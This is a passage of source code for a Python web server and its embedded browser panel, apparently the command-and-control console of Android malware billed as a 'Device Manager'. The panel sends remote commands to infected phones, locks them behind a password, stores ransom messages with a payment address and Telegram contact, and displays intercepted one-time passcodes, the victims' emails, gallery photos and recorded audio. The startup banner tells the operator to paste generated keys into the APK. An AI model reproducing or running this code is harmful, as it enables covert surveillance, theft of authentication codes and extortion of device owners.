    devSel.innerHTML = '<option>waiting for device...</option>';
    selected = null;
    statusEl.textContent = '● offline'; statusEl.className = 'offline';
    return;
  }
  devSel.innerHTML = arr.map(([id, name]) =>
    `<option value="${id}">${escape(name)} · ${id}</option>`).join('');
  if (!selected || !devices.has(selected)) selected = arr[0][0];
  devSel.value = selected;
  statusEl.textContent = '● online'; statusEl.className = 'online';
}
devSel.onchange = () => selected = devSel.value;

function send(cmd, args = {}) {
  if (!selected) return addLog('no device online', 'err');
  if (!ws || ws.readyState !== 1) return addLog('ws not connected', 'err');
  ws.send(JSON.stringify({ device_id: selected, cmd, args }));
  addLog(`SENT | ${cmd} → ${devices.get(selected) || selected}`, 'info');
}
function openLock() { document.getElementById('lockModal').classList.add('on'); }
function closeLock() { document.getElementById('lockModal').classList.remove('on'); }
function confirmLock() {
  const pw = document.getElementById('lockPw').value.trim() || '123';
  send('lock_device', { password: pw });
  closeLock();
}
function openRansom() { document.getElementById('ransomModal').classList.add('on'); }
function closeRansom() { document.getElementById('ransomModal').classList.remove('on'); }
async function saveRansom() {
  const msg = document.getElementById('ransomMsg').value;
  const addr = document.getElementById('ransomAddr').value;
  const tg = document.getElementById('ransomTg').value;
  await fetch('/api/ransom', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ msg, addr, tg }),
  });
  closeRansom();
}
function addLog(t, cls = 'ok') {
  const p = document.createElement('div');
  p.className = cls; p.textContent = t; logEl.prepend(p);
}
function renderOtp(list) {
  const box = document.getElementById('otpBox'); const el = document.getElementById('otpList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item">No OTP in last 5 min</div>'; return; }
  el.innerHTML = list.map(x =>
    `<div class="item"><strong>${escape(x.app)}</strong> — ${escape(x.title)}<br><span style="color:#4ade80">${escape(x.text)}</span><small>${x.iso} · ${x.ago_sec}s ago</small></div>`
  ).join('');
}
function renderEmails(list) {
  const box = document.getElementById('emailBox'); const el = document.getElementById('emailList');
  box.style.display = 'block';
  if (!list.length) { el.innerHTML = '<div class="item">No emails</div>'; return; }
  el.innerHTML = list.map(x =>
    `<div class="item"><strong>${escape(x.subject || '(no subject)')}</strong><small>from: ${escape(x.from)}</small><small style="color:#cbd5e1">${escape((x.preview || '').slice(0, 300))}</small></div>`
  ).join('');
}
function renderGallery(photos) {
  const box = document.getElementById('galleryBox'); const grid = document.getElementById('galleryGrid');
  box.style.display = 'block';
  if (!photos.length) { grid.innerHTML = '<div class="item">No photos</div>'; return; }
  grid.innerHTML = photos.map(p =>
    `<div class="photo-item" onclick="loadPhoto(${p.id})"><img src="data:image/jpeg;base64,${p.thumb}"/><small>${escape(p.name)}</small></div>`
  ).join('');
}
function loadPhoto(id) { send('gallery_full', { id }); }
function showPhoto(b64) {
  document.getElementById('photoImg').src = 'data:image/jpeg;base64,' + b64;
  document.getElementById('photoModal').classList.add('on');
}
document.getElementById('photoModal').onclick = () =>
  document.getElementById('photoModal').classList.remove('on');

function playAudio(b64) {
  const box = document.getElementById('audioBox');
  const list = document.getElementById('audioList');
  box.style.display = 'block';
  try {
    const binary = atob(b64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
    const blob = new Blob([bytes], { type: 'audio/mp4' });
    const url = URL.createObjectURL(blob);
    const audio = document.createElement('audio');
    audio.controls = true; audio.src = url;
    list.prepend(audio);
    audio.play().catch(() => {});
  } catch (e) { addLog('audio decode failed: ' + e.message, 'err'); }
}
function escape(s) {
  return String(s).replace(/[&<>"']/g, c => ({
    '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'
  }[c]));
}

// ─── boot ────────────────────────────────────────────────
const savedKey = localStorage.getItem(KEY_STORE);
if (savedKey && /^\d{5}$/.test(savedKey)) {
  startPanel(savedKey);
} else {
  document.getElementById('keyScreen').style.display = 'flex';
  document.getElementById('app').style.display = 'none';
  refreshKeyList();
}
</script>
</body></html>"""


@app.get("/", response_class=HTMLResponse)
async def panel():
    return PANEL_HTML


# ════════════════════════════════════════════════════════════════
#  ENTRYPOINT
# ════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    print("\n" + "═" * 52)
    print("  Device Manager — server running")
    print("═" * 52)
    print(f"  Local:   http://127.0.0.1:8000/")
    print(f"  LAN:     http://{lan_ip()}:8000/")
    print(f"  keys:    {KEYS_FILE}  ({len(KEYS)} keys)")
    print(f"  ransom:  {RANSOM_FILE}")
    if MASTER_KEY:
        print(f"  MASTER:  {MASTER_KEY}  (permanent, bypasses keys.json)")
    print("═" * 52)
    print("  open panel → 🎲 Generate Key → copy → paste in APK code.txt")
    print("═" * 52 + "\n")
    uvicorn.run(app, host="0.0.0.0", port=8000)